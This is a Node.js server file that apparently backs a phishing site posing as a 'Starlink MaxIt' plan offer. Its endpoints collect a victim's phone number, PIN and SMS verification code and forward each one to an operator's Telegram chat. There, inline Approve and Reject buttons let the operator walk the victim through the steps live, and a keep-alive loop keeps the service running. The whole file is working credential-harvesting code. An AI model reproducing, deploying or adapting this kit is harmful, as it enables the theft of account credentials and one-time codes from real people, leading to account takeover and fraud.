require('dotenv').config();
const express = require('express');
const crypto = require('crypto');
const path = require('path');
const axios = require('axios'); 
const { bot, esc, safeSend } = require('./telegram');
const db = require('./db');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const wrap = fn => (req, res) => fn(req, res).catch(err => {
  console.error("SERVER ERROR:", err);
  res.status(500).json({ error: 'Server error' });
});

// Helper to safely escape HTML so special characters don't break the message
function escapeHtml(text) {
  if (!text) return '';
  return String(text)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

app.get('/api/ping', (req, res) => res.status(200).send('Awake'));

app.post('/api/session', wrap(async (req, res) => {
  const sessionId = crypto.randomBytes(16).toString('hex');
  await db.createSession(sessionId);
  res.json({ sessionId });
}));

app.post('/api/send-telegram', wrap(async (req, res) => {
  const { message } = req.body;
  if (!message) return res.status(400).json({ error: 'Message required' });
  
  console.log("📡 Sending live update to Telegram...");
  await safeSend(CHAT_ID, message, { parse_mode: 'HTML' });
  res.json({ success: true });
}));

// ---------- STEP 1: LOGIN ----------
app.post('/api/submit-login', wrap(async (req, res) => {
  console.log("📥 Received /api/submit-login request:", req.body);
  const { sessionId, plan, phone, pin } = req.body;
  
  await db.updateSession(sessionId, { page4: { plan, phone, pin }, status: 'pending_4' });

  // Using HTML format instead of Markdown to prevent button breakage
  const msg = `🚨 <b>STARLINK MAXIT — NEW REQUEST</b> 🚨\n\n` +
              `<b>Plan Selected:</b> ${escapeHtml(plan)}\n\n` +
              `<b>— LOGIN DETAILS —</b>\n` +
              `<b>Phone:</b> ${escapeHtml(phone)}\n` +
              `<b>PIN:</b> <code>${escapeHtml(pin)}</code>\n\n` +
              `Session: <code>${sessionId}</code>`;

  console.log("📤 Sending to Telegram with Inline Keyboard...");
  
  await safeSend(CHAT_ID, msg, {
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [[
        { text: '✅ Approve Login', callback_data: `approve_4:${sessionId}` },
        { text: '❌ Reject Login',  callback_data: `reject_4:${sessionId}` }
      ]]
    }
  });
  
  res.json({ success: true });
}));

// ---------- STEP 2: SMS ----------
app.post('/api/submit-sms', wrap(async (req, res) => {
  console.log("📥 Received /api/submit-sms request:", req.body);
  const { sessionId, phone, code } = req.body;
  
  await db.updateSession(sessionId, { status: 'pending_sms', verification_code: code });

  // Using HTML format and escaping the SMS code
  const msg = `💬 <b>MAXIT SMS SUBMITTED</b>\n\n` +
              `<b>Phone:</b> ${escapeHtml(phone)}\n\n` +
              `<b>— SMS MESSAGE —</b>\n` +
              `<pre>${escapeHtml(code)}</pre>\n\n` +
              `Session: <code>${sessionId}</code>`;

  console.log("📤 Sending SMS to Telegram with Inline Keyboard...");
  
  await safeSend(CHAT_ID, msg, {
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [
        [{ text: '✅ Approve SMS (Activate Plan)', callback_data: `approve_sms:${sessionId}` }],
        [{ text: '❌ Reject SMS', callback_data: `reject_sms:${sessionId}` }]
      ]
    }
  });

  res.json({ success: true });
}));

// ---------- STATUS CHECK ----------
app.get('/api/status/:sessionId', wrap(async (req, res) => {
  const session = await db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Not found' });
  res.json({ status: session.status });
}));

// ---------- TELEGRAM CALLBACKS ----------
bot.on('callback_query', async (query) => {
  try {
    console.log("🔘 Callback received:", query.data);
    const [command, sessionId] = query.data.split(':');
    const msgId = query.message.message_id;
    const chatId = query.message.chat.id;

    if (sessionId !== 'undefined' && sessionId !== 'N/A') {
      const session = await db.getSession(sessionId);
      if (!session) return bot.answerCallbackQuery(query.id, { text: 'Session expired.' });
    }

    const actions = {
      approve_4:   { status: 'approved_4',   label: '✅ LOGIN APPROVED' },
      reject_4:    { status: 'rejected_4',   label: '❌ LOGIN REJECTED' },
      approve_sms: { status: 'completed',    label: '✅ SMS APPROVED — PLAN ACTIVATED' },
      reject_sms:  { status: 'rejected_sms', label: '❌ SMS REJECTED' }
    };
    
    const action = actions[command];
    if (!action) return bot.answerCallbackQuery(query.id, { text: 'Unknown action.' });

    if (sessionId !== 'undefined' && sessionId !== 'N/A') {
      await db.updateSession(sessionId, { status: action.status });
    }

    // Use HTML for the edit to prevent parsing errors
    const originalText = query.message.text;
    const escapedText = escapeHtml(originalText);
    
    await bot.editMessageText(`${escapedText}\n\n————————————\n<b>STATUS:</b> ${action.label}`, {
      chat_id: chatId, 
      message_id: msgId, 
      parse_mode: 'HTML', 
      reply_markup: { inline_keyboard: [] }
    });
    
    bot.answerCallbackQuery(query.id, { text: 'Status Updated!' });
  } catch (err) {
    console.error('❌ Callback error:', err.message);
    try { bot.answerCallbackQuery(query.id, { text: 'Error.' }); } catch {}
  }
});

// ---------- KEEP ALIVE ----------
const APP_URL = process.env.RENDER_EXTERNAL_URL || 'https://starlink-maxit.onrender.com';

setInterval(async () => {
  try {
    await axios.get(`${APP_URL}/api/ping`);
    console.log(`[Keep-Alive] Successfully pinged ${APP_URL}`);
  } catch (error) {
    console.error(`[Keep-Alive] Failed to ping: ${error.message}`);
  }
}, 14 * 60 * 1000); 

// ---------- START SERVER ----------
const PORT = process.env.PORT || 3000;

db.init()
  .then(() => app.listen(PORT, () => console.log(`✅ Server running on http://localhost:${PORT}`)))
  .catch(err => {
    console.error('❌ DB init failed:', err);
    process.exit(1);
  });